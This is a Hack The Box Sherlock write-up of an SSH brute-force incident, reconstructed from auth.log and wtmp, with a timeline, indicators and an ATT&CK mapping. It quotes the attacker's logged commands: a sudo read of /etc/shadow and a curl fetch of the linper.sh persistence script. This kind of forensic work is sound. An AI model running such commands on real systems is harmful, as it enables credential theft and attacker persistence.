# Brutus — Sherlock (Very Easy)

**Platform:** Hack The Box — Sherlocks  
**Category:** Digital Forensics & Incident Response (DFIR)  
**Difficulty:** Very Easy  
**Status:** Completed

## Completion Proof

[View Hack The Box Achievement](https://labs.hackthebox.com/achievement/sherlock/2578759/631)

## 1. Challenge Summary

Brutus is a Linux authentication-log investigation focused on an SSH password-guessing attack against a server. The investigation uses authentication records and binary login-session history to reconstruct the initial access, the attacker's interactive session, creation of a secondary local account, privilege assignment, and subsequent use of `sudo`.

The central forensic distinction is that **authentication success and an interactive terminal session are different events**. The `auth.log` records authentication and PAM/session activity, while `wtmp` provides the login-session record needed to identify the attacker's manual terminal session.

## 2. Lab Objective and Scope

The objective was to:

- Identify the source address responsible for repeated SSH password failures.
- Determine which account was successfully accessed.
- Correlate authentication records with the corresponding interactive session.
- Identify the session ID and its end time.
- Detect creation of a secondary local account and addition to a privileged group.
- Identify the privileged command used to retrieve a remote script.
- Map only the behaviors supported by the logs to MITRE ATT&CK.

The exercise is based on the supplied Linux log artifacts. The report does not claim live access to the host, recovery of the attacker's password, execution of the downloaded script, or successful persistence beyond the account and group changes recorded in the logs.

## 3. Evidence and Tools

### 3.1 Artifacts

| Artifact | Format | Forensic value |
|---|---|---|
| `auth.log` | Text / syslog-style authentication log | SSH authentication attempts, PAM session events, local account operations, group changes, and commands invoked through `sudo`. |
| `wtmp` | Binary login accounting database | Historical login/logout records, terminal identifiers, usernames, source hosts, and session timestamps. |

`wtmp` is not a text log and should be parsed with a compatible utility such as `last` or `utmpdump`. The two artifacts provide complementary views: authentication records help explain how access was obtained, while session accounting confirms when a terminal session was established and ended.

### 3.2 Tools and Commands

The investigation used Linux command-line log analysis concepts and tools, including:

- `grep` / `grep -E` — locate failed and successful SSH authentication, account changes, session events, and `sudo` records.
- `sort` and `uniq` — summarize repeated log fields and identify recurring sources.
- `last -f wtmp` — interpret historical login sessions.
- `utmpdump` — inspect the underlying session records when needed.

Example queries for reproducing the investigation:

```bash
grep -E 'Failed password|Accepted password' auth.log
grep -E 'New session|Removed session|useradd|usermod|sudo:' auth.log
grep 'session 37' auth.log
last -f wtmp
```

These are example queries for the relevant artifact fields; the report's conclusions are based on the recorded findings below.

## 4. Investigation Workflow and Findings

### 4.1 Identify the Brute-Force Source

Reviewing the SSH failure records reveals repeated password attempts from:

```text
65.2.161.68
```

The repeated failures against the `root` account, followed by a successful password authentication from the same source, support the conclusion that this was a password-guessing attack rather than an isolated failed login.

The authentication log also contains activity from other addresses. The source attribution is based on the repeated failure pattern and the subsequent successful root authentication, not merely on an address appearing in the log.

### 4.2 Identify the Account Accessed

The successful SSH authentication was for:

```text
root
```

The relevant authentication sequence includes a short-lived session event around 06:31:40. It should not be confused with the later interactive session. The corresponding session activity opens and closes within the same second, whereas `wtmp` records a later root terminal session from the brute-force source.

This distinction prevents an authentication event from being incorrectly treated as proof that the attacker had already established the interactive session used for post-compromise activity.

### 4.3 Correlate the Manual Login with wtmp

The manual root terminal session is recorded as session **37**.

The authentication log records the new session at 06:32:44, and the corresponding `wtmp` user record is timestamped one second later:

| Source | Time (UTC, as used in the challenge) | Finding |
|---|---|---|
| `auth.log` | 2024-03-06 06:32:44 | New session 37 for user `root`. |
| `wtmp` | 2024-03-06 06:32:45 | Interactive `root` session from `65.2.161.68` on `pts/1`. |

The one-second difference is consistent with the two artifacts recording different stages of the login workflow: authentication/session creation and the login accounting record.

### 4.4 Identify the Persistence Account

At **2024-03-06 06:35:15**, the authentication log records creation of a new local account:

```text
cyberjunkie
```

The same timestamp shows the account being added to the `sudo` group. This is a material privilege change: the account was not merely created; it was also granted the ability to invoke commands through `sudo`.

The event supports two separate findings:

1. A new local account was created.
2. The new account was added to a privileged local group.

### 4.5 Determine When the First Interactive Root Session Ended

The session record for session 37 ends at:

```text
2024-03-06 06:37:24 UTC
```

This timestamp is consistent with the corresponding logout/session-removal records. It is the end of the first interactive root session, not the timestamp of the earlier short-lived authentication event.

### 4.6 Investigate Activity Under the New Account

The attacker subsequently establishes a session as `cyberjunkie`. The `sudo` records show two privileged commands:

| Time (UTC) | Account | Recorded command | Interpretation |
|---|---|---|---|
| 2024-03-06 06:37:57 | `cyberjunkie` | `/usr/bin/cat /etc/shadow` | Attempted privileged access to the local password-hash database. |
| 2024-03-06 06:39:38 | `cyberjunkie` | `/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh` | Invoked `curl` with elevated privileges to request a remote shell script. |

The full command recorded for the script request is:

```text
/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh
```

The command line is evidence that `curl` was invoked through `sudo`. The authentication log does not include the HTTP response body, transfer result, saved-file path, or a later execution event. Therefore, the report does **not** claim that the script was successfully saved or executed.

## 5. Reconstructed Timeline

| Date and time (UTC) | Event | Evidence source |
|---|---|---|
| 2024-03-06 06:31 onward | Repeated SSH password failures from `65.2.161.68` | `auth.log` |
| 2024-03-06 06:31:40 | Successful root password authentication and a short-lived session event | `auth.log` |
| 2024-03-06 06:32:44 | New interactive root session 37 recorded | `auth.log` |
| 2024-03-06 06:32:45 | Root terminal session from `65.2.161.68` on `pts/1` | `wtmp` |
| 2024-03-06 06:35:15 | Local account `cyberjunkie` created and added to `sudo` | `auth.log` |
| 2024-03-06 06:37:24 | First interactive root session ends | `auth.log` / `wtmp` |
| 2024-03-06 06:37:35 | Subsequent session under `cyberjunkie` | `wtmp` |
| 2024-03-06 06:37:57 | `cyberjunkie` invokes `sudo` to read `/etc/shadow` | `auth.log` |
| 2024-03-06 06:39:38 | `cyberjunkie` invokes `sudo` to run `curl` against the remote `linper.sh` URL | `auth.log` |

## 6. Challenge Findings and Answers

| # | Challenge question | Finding |
|---:|---|---|
| 1 | IP address used for the SSH brute-force attack | `65.2.161.68` |
| 2 | Account successfully accessed | `root` |
| 3 | UTC timestamp of the attacker's manual interactive login | `2024-03-06 06:32:45` |
| 4 | Session number assigned to the root session | `37` |
| 5 | New account created for persistence | `cyberjunkie` |
| 6 | MITRE ATT&CK sub-technique for local account creation | `T1136.001` |
| 7 | Time the first interactive SSH session ended | `2024-03-06 06:37:24` |
| 8 | Full command invoked through sudo to request the script | `/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh` |

## 7. Indicators and Artifacts

| Type | Value | Context |
|---|---|---|
| Source IP | `65.2.161.68` | Repeated SSH failures and subsequent root session. |
| Target account | `root` | Account successfully accessed. |
| Local account | `cyberjunkie` | Account created during the intrusion and later used for SSH access. |
| Privileged group | `sudo` | Group membership granted to `cyberjunkie`. |
| Session ID | `37` | Interactive root session. |
| Terminal | `pts/1` | Terminal associated with the recorded interactive session and later activity. |
| File path | `/etc/shadow` | Target of a privileged `cat` command. |
| URL | `https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh` | Remote script URL passed to `curl`. |

## 8. MITRE ATT&CK Mapping

| Technique | Name | Supporting evidence |
|---|---|---|
| [T1110.001](https://attack.mitre.org/techniques/T1110/001/) | Brute Force: Password Guessing | Repeated SSH password failures followed by successful authentication for `root`. |
| [T1136.001](https://attack.mitre.org/techniques/T1136/001/) | Create Account: Local Account | Authentication log records creation of `cyberjunkie`. |
| [T1098.007](https://attack.mitre.org/techniques/T1098/007/) | Account Manipulation: Additional Local or Domain Groups | The new account is added to the `sudo` group. |
| [T1078.003](https://attack.mitre.org/techniques/T1078/003/) | Valid Accounts: Local Accounts | The attacker subsequently authenticates using the newly created local account `cyberjunkie`. |
| [T1548.003](https://attack.mitre.org/techniques/T1548/003/) | Abuse Elevation Control Mechanism: Sudo and Sudo Caching | The new account uses `sudo` to run commands as root. |

The `curl` command is consistent with an attempted ingress transfer, but the available records do not show a successful response, file creation, or execution. T1105 is therefore not presented as a confirmed transfer.

## 9. Investigation Actions Completed

- Reviewed the supplied `auth.log` authentication records.
- Identified repeated SSH password failures and correlated them with the successful root authentication.
- Parsed the `wtmp` session history to distinguish authentication time from interactive login time.
- Correlated session ID 37 across the authentication and login-accounting records.
- Identified local account creation and the addition to the `sudo` group.
- Reviewed the new account's login and privileged command records.
- Extracted the remote script URL and preserved the exact command line from the log.
- Reconstructed the attack timeline and mapped supported behaviors to MITRE ATT&CK.

## 10. Investigation Boundaries and Analyst Notes

- The logs identify the source IP address but do not establish the attacker's real-world identity.
- A successful password authentication and an interactive terminal session are separate events; both artifacts are needed to reconstruct the timeline accurately.
- The creation of `cyberjunkie` and addition to `sudo` are directly recorded. The long-term use of the account beyond the observed login is not established by these artifacts.
- The `cat /etc/shadow` command is recorded as a sudo invocation. The actual command output and any extracted hashes are not preserved in the documented evidence.
- The `curl` command is recorded, but the logs do not prove the remote script was fully transferred, saved to disk, or executed.
- The challenge artifacts are log evidence, not a complete disk image. They cannot establish all actions performed on the host.

## 11. Conclusion

Brutus documents an SSH password-guessing attack against a Linux server in which the source address `65.2.161.68` successfully authenticated as `root`. The attacker established an interactive root session (session 37), created the local account `cyberjunkie`, added it to the `sudo` group, and later used that account to issue privileged commands.

The final observed command used `sudo` to invoke `curl` against a remote `linper.sh` script. The authentication logs preserve the command line but do not establish successful download, file creation, or execution of the script.

**Final Assessment:** True Positive — SSH password guessing followed by privileged access, local-account persistence, and subsequent sudo activity.

---

[Back to Sherlocks](./README.md) · [Back to Hack The Box](../README.md)
